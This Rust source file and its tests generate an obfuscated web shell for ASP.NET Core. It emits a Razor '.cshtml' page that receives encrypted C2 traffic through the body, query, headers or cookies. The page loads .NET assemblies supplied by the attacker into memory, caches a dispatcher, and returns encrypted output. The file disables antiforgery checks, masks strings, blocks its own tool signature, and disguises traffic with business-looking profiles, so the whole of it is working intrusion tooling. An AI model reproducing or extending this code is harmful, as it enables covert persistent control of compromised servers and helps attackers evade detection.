//! Self-developed .NET Core / ASP.NET Core payload generator for Razor `.cshtml` files.
//!
//! Mirrors the C# (.NET Framework) and Java generators: the same resolved [`C2Inputs`]
//! (chain steps, keys, request carrier, response envelope) drive the request channel,
//! decryption chain, response encryption chain and response envelope. The generated
//! `.cshtml` is a Razor Page containing inline local functions (no classes, no external
//! files). Runtime assemblies (`relay_core.dll` + `relay_m_*.dll`) are NOT embedded: the
//! Rust driver sends WSN1 bootstrap frames carrying gzip-compressed .NET Core assemblies
//! on demand, and the page loads them into the default `AssemblyLoadContext` while
//! caching the dispatch delegate in `AppDomain.CurrentDomain` data keyed by a random
//! runtime key.

use ws_core::{Result, WsError};
use ws_traffic::{C2Profile, RequestCarrierKind, ResponseChannelKind};

use crate::generator::GenerateOutput;
use crate::wsnext_c2::{
    build_profile_inputs, build_simple_inputs, check_supported_steps, split_bytes_token,
    split_str_token, C2Inputs, CHANNEL_TOKEN,
};
use crate::wsnext_csharp::{
    build_cs_helpers, build_request_decrypt, build_response_encrypt, build_step_methods,
    channel_start_end, cs_bytes, cs_masked_str_expr, cstr, profile_content_type, unique_cs_ident,
    wrap_channel_code, CS_HELPER_COOKIE_VALUE, CS_HELPER_READ_ALL_BYTES, CS_STR_MASK,
};

const NC_READ_ALL_BYTES_HELPER: &str = r#"public static byte[] ReadAllBytes(System.IO.Stream s){System.IO.MemoryStream ms=new System.IO.MemoryStream(); s.CopyToAsync(ms).GetAwaiter().GetResult(); return ms.ToArray();}"#;

const NC_COOKIE_HELPER: &str = r#"public static string CookieValue(Microsoft.AspNetCore.Http.HttpRequest r, string name){string c=r.Cookies[name]; return c==null?"":c;}"#;

const NC_QUERY_PARAM_HELPER: &str = r#"public static byte[] QueryParamBytes(string qs,string name){if(qs==null)return new byte[0]; if(qs.Length>0&&qs[0]=='?')qs=qs.Substring(1); string[] parts=qs.Split('&'); for(int i=0;i<parts.Length;i++){int eq=parts[i].IndexOf('='); string k=eq>=0?parts[i].Substring(0,eq):parts[i]; string v=eq>=0?parts[i].Substring(eq+1):""; if(utf8s(PercentDecode(k))==name){return PercentDecode(v);}} return new byte[0];}"#;

/// Convert `public static <method>` declarations from the shared C# snippets into
/// Razor code-block local functions (`<method>`).
fn to_local_functions(code: &str) -> String {
    code.lines()
        .map(|line| line.strip_prefix("public static ").unwrap_or(line))
        .collect::<Vec<_>>()
        .join("\n")
}

fn random_runtime_key() -> String {
    use rand::Rng;
    const CHARS: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789";
    let mut rng = rand::thread_rng();
    let mut s = String::with_capacity(16);
    for _ in 0..16 {
        s.push(CHARS[rng.gen_range(0..CHARS.len())] as char);
    }
    s
}

/// Request carrier extraction for ASP.NET Core (`HttpRequest`).
fn build_netcore_request_channel(inputs: &C2Inputs) -> Result<String> {
    let spec = &inputs.spec;
    let carrier = &inputs.carrier;
    let mut code = String::new();
    match carrier.kind {
        RequestCarrierKind::RawBody => {
            code.push_str("byte[] requestData = ReadAllBytes(Request.Body);\n");
            let template = if carrier.template.is_empty() {
                CHANNEL_TOKEN.as_bytes().to_vec()
            } else {
                carrier.template.as_bytes().to_vec()
            };
            let (pre, suf) = split_bytes_token(&template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(&pre),
                    cs_bytes(&suf)
                ));
            }
        }
        RequestCarrierKind::FormParam => {
            code.push_str(&format!(
                "byte[] requestData = FormFieldBytes(utf8s(ReadAllBytes(Request.Body)), \"{}\");\nif (requestData == null || requestData.Length == 0) requestData = QueryParamBytes(Request.QueryString.Value, \"{}\");\n",
                cstr(&carrier.name),
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::UrlParam => {
            code.push_str(&format!(
                "byte[] requestData = QueryParamBytes(Request.QueryString.Value, \"{}\");\n",
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::QueryRaw => {
            code.push_str(
                "byte[] requestData = PercentDecode(System.Text.Encoding.GetEncoding(28591).GetBytes((Request.QueryString.Value ?? \"\").TrimStart('?')));\n",
            );
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::Header => {
            code.push_str(&format!(
                "byte[] requestData = PercentDecode(System.Text.Encoding.GetEncoding(28591).GetBytes(Request.Headers[\"{}\"].ToString()));\n",
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
        RequestCarrierKind::Cookie => {
            code.push_str(&format!(
                "byte[] requestData = PercentDecode(System.Text.Encoding.GetEncoding(28591).GetBytes(CookieValue(Request, \"{}\")));\n",
                cstr(&carrier.name)
            ));
            let (pre, suf) = split_str_token(&carrier.template);
            if !pre.is_empty() || !suf.is_empty() {
                code.push_str(&format!(
                    "requestData = StripBetween(requestData, {}, {});\n",
                    cs_bytes(pre.as_bytes()),
                    cs_bytes(suf.as_bytes())
                ));
            }
        }
    }
    let start_len = spec.request_channel_start.len();
    let end_len = spec.request_channel_end.len();
    if start_len + end_len > 0 {
        code.push_str(&format!(
            "requestData = StripAppends(requestData, {}, {});\n",
            start_len, end_len
        ));
    }
    Ok(code)
}

/// Response envelope headers/status for ASP.NET Core `HttpResponse`.
fn build_netcore_response_headers(inputs: &C2Inputs) -> String {
    let spec = &inputs.spec;
    let mut code = String::new();
    let channel_header = match &spec.response_channel {
        ResponseChannelKind::Header(name) => Some(name.clone()),
        _ => None,
    };
    let channel_cookie = match &spec.response_channel {
        ResponseChannelKind::Cookie(name) => Some(name.clone()),
        _ => None,
    };
    for (k, v) in &spec.response_headers {
        if channel_header
            .as_deref()
            .is_some_and(|n| n.eq_ignore_ascii_case(k))
            || v.contains(CHANNEL_TOKEN)
            || k.eq_ignore_ascii_case("content-type")
        {
            continue;
        }
        code.push_str(&format!(
            "Response.Headers[\"{}\"] = \"{}\";\n",
            cstr(k),
            cstr(v)
        ));
    }
    for (k, v) in &spec.response_cookies {
        if channel_cookie
            .as_deref()
            .is_some_and(|n| n.eq_ignore_ascii_case(k))
            || v.contains(CHANNEL_TOKEN)
        {
            continue;
        }
        code.push_str(&format!(
            "Response.Cookies.Append(\"{}\", \"{}\");\n",
            cstr(k),
            cstr(v)
        ));
    }
    if spec.response_code != 0 && spec.response_code != 200 {
        code.push_str(&format!("Response.StatusCode = {};\n", spec.response_code));
    }
    code
}

fn build_netcore_response_write(inputs: &C2Inputs) -> String {
    let mut code = build_netcore_response_headers(inputs);
    match &inputs.spec.response_channel {
        ResponseChannelKind::Body => {
            let (prefix, suffix) = channel_start_end(inputs);
            code.push_str(&wrap_channel_code(inputs));
            match profile_content_type(inputs) {
                Some(ct) => code.push_str(&format!("Response.ContentType = \"{}\";\n", cstr(&ct))),
                None => code.push_str("Response.ContentType = \"application/octet-stream\";\n"),
            }
            code.push_str("System.IO.MemoryStream _outBody = new System.IO.MemoryStream();\n");
            if !prefix.is_empty() {
                code.push_str(&format!(
                    "_outBody.Write({}, 0, {});\n",
                    cs_bytes(&prefix),
                    prefix.len()
                ));
            }
            code.push_str(
                "if (responseData != null) _outBody.Write(responseData, 0, responseData.Length);\n",
            );
            if !suffix.is_empty() {
                code.push_str(&format!(
                    "_outBody.Write({}, 0, {});\n",
                    cs_bytes(&suffix),
                    suffix.len()
                ));
            }
            code.push_str("byte[] _outBytes = _outBody.ToArray();\n");
            code.push_str(
                "Response.Body.WriteAsync(_outBytes, 0, _outBytes.Length).GetAwaiter().GetResult();\n",
            );
        }
        ResponseChannelKind::Header(name) => {
            code.push_str(&wrap_channel_code(inputs));
            code.push_str(&format!(
                "Response.Headers[\"{}\"] = System.Text.Encoding.GetEncoding(28591).GetString(responseData);\n",
                cstr(name)
            ));
        }
        ResponseChannelKind::Cookie(name) => {
            code.push_str(&wrap_channel_code(inputs));
            code.push_str(&format!(
                "Response.Cookies.Append(\"{}\", PercentEncode(responseData));\n",
                cstr(name)
            ));
        }
    }
    code
}

/// Build the local WSN1 loader/dispatch function for .NET Core. The runtime assemblies are
/// loaded into `AssemblyLoadContext.Default` so extension modules resolve `relay_core`
/// against the already-loaded dispatcher.
fn build_netcore_loader(runtime_key: &str, dispatch_fn: &str, magic: [u8; 4]) -> String {
    let mut used = vec![dispatch_fn.to_string()];
    let helper = unique_cs_ident(&mut used);
    r#"string runtimeKey = "__RKEY__";
byte[] __FN__(byte[] requestData) {
  System.Func<byte[], byte[]> d = null;
  System.Reflection.MethodInfo attach = null;
  object[] st = (object[])System.AppDomain.CurrentDomain.GetData(runtimeKey);
  if (st != null && st.Length >= 2) {
    d = (System.Func<byte[], byte[]>)st[0];
    attach = (System.Reflection.MethodInfo)st[1];
  }
  bool __HASMARK__(byte[] b) {
    byte[] t = new byte[] { 113, 0, 55, 0, 76, 0, 50, 0, 120, 0, 86, 0, 57, 0, 109, 0, 78, 0, 52, 0, 107, 0, 82, 0, 56, 0, 115, 0, 84, 0, 49, 0 };
    if (b == null || b.Length < t.Length) return false;
    for (int i = 0; i + t.Length <= b.Length; i++) {
      bool ok = true;
      for (int j = 0; j < t.Length; j++) { if (b[i + j] != t[j]) { ok = false; break; } }
      if (ok) return true;
    }
    return false;
  }
  if (requestData != null && requestData.Length >= 8 && (requestData[0] & 0xff) == 0x__M0__ && (requestData[1] & 0xff) == 0x__M1__ && (requestData[2] & 0xff) == 0x__M2__ && (requestData[3] & 0xff) == 0x__M3__) {
    int n = (requestData[4] << 24) | (requestData[5] << 16) | (requestData[6] << 8) | requestData[7];
    if (n < 1 || n > 64) return null;
    int off = 8;
    System.Collections.Generic.List<byte[]> codes = new System.Collections.Generic.List<byte[]>();
    for (int i = 0; i < n; i++) {
      if (off + 4 > requestData.Length) return null;
      int nl = (requestData[off] << 24) | (requestData[off + 1] << 16) | (requestData[off + 2] << 8) | requestData[off + 3];
      off += 4;
      if (nl < 0 || off + nl + 4 > requestData.Length) return null;
      off += nl;
      int cl = (requestData[off] << 24) | (requestData[off + 1] << 16) | (requestData[off + 2] << 8) | requestData[off + 3];
      off += 4;
      if (cl < 1 || off + cl > requestData.Length) return null;
      byte[] code = new byte[cl];
      System.Buffer.BlockCopy(requestData, off, code, 0, cl);
      off += cl;
      codes.Add(code);
    }
    int start = 0;
    if (d == null) {
      if (codes.Count < 1) return null;
      byte[] rawCore = Gunzip(codes[0]);
      System.Reflection.Assembly coreAsm = System.Runtime.Loader.AssemblyLoadContext.Default.LoadFromStream(new System.IO.MemoryStream(rawCore));
      string tn = __TYPEEXPR__;
      string mn = __METHODOEXPR__;
      string ae = __ATTACHEXPR__;
      System.Type t = coreAsm.GetType(tn, true);
      System.Reflection.MethodInfo dm = t.GetMethod(mn, System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
      d = (System.Func<byte[], byte[]>)System.Delegate.CreateDelegate(typeof(System.Func<byte[], byte[]>), dm);
      attach = t.GetMethod(ae, System.Reflection.BindingFlags.Public | System.Reflection.BindingFlags.Static);
      System.AppDomain.CurrentDomain.SetData(runtimeKey, new object[] { d, attach });
      start = 1;
    }
    for (int i = start; i < codes.Count; i++) {
      byte[] rawCode = Gunzip(codes[i]);
      if (start == 0 && i == 0 && __HASMARK__(rawCode)) continue;
      System.Reflection.Assembly ext = System.Runtime.Loader.AssemblyLoadContext.Default.LoadFromStream(new System.IO.MemoryStream(rawCode));
      if (attach != null) attach.Invoke(null, new object[] { ext });
    }
    int rest = requestData.Length - off;
    if (rest < 2) return null;
    byte[] json = new byte[rest];
    System.Buffer.BlockCopy(requestData, off, json, 0, rest);
    return d(json);
  }
  if (d == null) return null;
  return d(requestData);
}"#
    .replace("__RKEY__", runtime_key)
    .replace("__TYPEEXPR__", &cs_masked_str_expr("Kx7Qm.Runtime", CS_STR_MASK))
    .replace("__METHODOEXPR__", &cs_masked_str_expr("Dispatch", CS_STR_MASK))
    .replace("__ATTACHEXPR__", &cs_masked_str_expr("Attach", CS_STR_MASK))
    .replace("__FN__", dispatch_fn)
    .replace("__HASMARK__", &helper)
    .replace("__M0__", &format!("{:02x}", magic[0]))
    .replace("__M1__", &format!("{:02x}", magic[1]))
    .replace("__M2__", &format!("{:02x}", magic[2]))
    .replace("__M3__", &format!("{:02x}", magic[3]))
}

fn render_netcore_container(code: &str) -> String {
    format!(
        "@page\n@attribute [Microsoft.AspNetCore.Mvc.IgnoreAntiforgeryToken]\n@{{\n{code}\n}}\n"
    )
}

/// Render a .NET Core ASP.NET Core payload (`.cshtml`) from a `C2Profile`.
pub fn render_netcore_payload(
    profile: Option<&C2Profile>,
    req_chain: &str,
    resp_chain: &str,
    user_key: &str,
    user_bind_key: &str,
    obfuscate: Option<&crate::obfuscate::CSharpObfuscateOptions>,
    filename: Option<&str>,
) -> Result<GenerateOutput> {
    let inputs = match profile {
        Some(p) => build_profile_inputs(p, user_key, user_bind_key)?,
        None => build_simple_inputs(req_chain, resp_chain, user_key, user_bind_key)?,
    };
    check_supported_steps(&inputs.req_steps, "request chain")?;
    check_supported_steps(&inputs.resp_steps, "response chain")?;

    let runtime_key = random_runtime_key();
    let dispatch_fn = unique_cs_ident(&mut vec![]);
    let magic = ws_traffic::payload_frame_magic(&inputs.keys.bind_key);
    let loader = build_netcore_loader(&runtime_key, &dispatch_fn, magic);
    let steps = build_step_methods(&inputs)?;
    let req_channel = build_netcore_request_channel(&inputs)?;
    let req_dec = build_request_decrypt(&inputs)?;
    let resp_enc = build_response_encrypt(&inputs)?;
    let resp_write = build_netcore_response_write(&inputs);
    let need_query_helper = matches!(
        inputs.carrier.kind,
        RequestCarrierKind::FormParam | RequestCarrierKind::UrlParam
    );

    let mut body = String::new();
    body.push_str(&loader);
    body.push('\n');
    if need_query_helper {
        body.push_str(NC_QUERY_PARAM_HELPER);
        body.push('\n');
    }
    body.push_str(&steps);
    if !steps.is_empty() {
        body.push('\n');
    }
    body.push_str("try {\n");
    body.push_str("var Request = Context.Request;\n");
    body.push_str("var Response = Context.Response;\n");
    body.push_str(&req_channel);
    body.push_str(&req_dec);
    body.push_str(&format!(
        "byte[] responseData = {}(requestData);\n",
        dispatch_fn
    ));
    body.push_str("if (responseData == null) { return; }\n");
    body.push_str(&resp_enc);
    body.push_str(&resp_write);
    body.push_str("} catch (System.Exception) { }\n");

    let helpers = build_cs_helpers(&body);
    let helpers = helpers
        .replace(CS_HELPER_COOKIE_VALUE, NC_COOKIE_HELPER)
        .replace(CS_HELPER_READ_ALL_BYTES, NC_READ_ALL_BYTES_HELPER);
    let full = format!("Layout = null;\n{}\n{}", helpers, body);
    let mut code = to_local_functions(&full);
    if let Some(opts) = obfuscate {
        code = crate::obfuscate::obfuscate_csharp(&code, opts);
    }
    let rendered = render_netcore_container(&code);
    if let Some(pos) = rendered.to_ascii_lowercase().find("wsnext") {
        let lo = pos.saturating_sub(40);
        let hi = (pos + 40).min(rendered.len());
        return Err(WsError::Generator(format!(
            "generated .NET Core payload contains forbidden signature: ...{}...",
            &rendered[lo..hi]
        )));
    }
    let out_name = filename
        .map(str::to_string)
        .unwrap_or_else(|| "server.cshtml".to_string());
    Ok(GenerateOutput {
        bytes: rendered.into_bytes(),
        filename: out_name,
        warnings: Vec::new(),
        info: Vec::new(),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use ws_traffic::C2Profile;

    const PROFILE: &str = r#"name: test_netcore
supportPayload:
  - java
  - dotnet
requestEncryptionChain: "xor->gzip->base64->json"
responseDecryptionChain: "xor->gzip->base64->json"
staticVars:
  xorKey: "0123456789abcdef"
  bindKey: "param"
request:
  requestMethod: POST
  requestHeaders:
    Content-Type: "application/json"
  requestBody: "@@@CHANNEL"
response:
  responseCode: 200
  responseBody: "@@@CHANNEL"
"#;

    #[test]
    fn generates_cshtml_from_profile() {
        let p = C2Profile::parse("test_netcore", PROFILE).unwrap();
        let out = render_netcore_payload(Some(&p), "", "", "k", "test-pass", None, None).unwrap();
        assert_eq!(out.filename, "server.cshtml");
        let text = String::from_utf8(out.bytes).unwrap();
        assert!(text.starts_with(
            "@page\n@attribute [Microsoft.AspNetCore.Mvc.IgnoreAntiforgeryToken]\n@{"
        ));
        assert!(text.contains("Layout = null;"));
        assert!(text.contains("Context.Request"));
        assert!(text.contains("ReadAllBytes(Request.Body)"));
        assert!(text.contains("System.Runtime.Loader.AssemblyLoadContext.Default.LoadFromStream"));
        assert!(text.contains("Response.Body.WriteAsync("));
        assert!(text.contains("xor("));
        assert!(text.contains("jsonDecode("));
        assert!(text.contains("Gunzip("));
        assert!(!text.to_ascii_lowercase().contains("wsnext"));
        assert!(!text.contains("{{"));
    }

    #[test]
    fn form_profile_uses_form_helper_and_business_fields() {
        let yaml = std::fs::read_to_string(concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/../../assets/profiles/business/biz_oa_attachment_upload.yaml"
        ))
        .unwrap();
        let p = C2Profile::parse("biz_oa_attachment_upload", &yaml).unwrap();
        let out = render_netcore_payload(Some(&p), "", "", "k", "test-pass", None, None).unwrap();
        let text = String::from_utf8(out.bytes).unwrap();
        assert!(text.contains("fileData"));
        assert!(text.contains("FormFieldBytes("));
        assert!(text.contains("QueryParamBytes("));
        assert!(text.contains("application/json;charset=UTF-8"));
        assert!(!text.contains("pass123456"));
        assert!(!text.to_ascii_lowercase().contains("wsnext"));
    }

    #[test]
    fn obfuscated_netcore_payload_hides_strings() {
        let p = C2Profile::parse("test_netcore", PROFILE).unwrap();
        let opts = crate::CSharpObfuscateOptions::default();
        let out = render_netcore_payload(
            Some(&p),
            "",
            "",
            "k",
            "test-pass",
            Some(&opts),
            Some("x.cshtml"),
        )
        .unwrap();
        assert_eq!(out.filename, "x.cshtml");
        let text = String::from_utf8(out.bytes).unwrap();
        assert!(
            text.contains("System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(\"")
        );
        assert!(!text.to_ascii_lowercase().contains("wsnext"));
        assert!(!text.contains("{{"));
    }
}
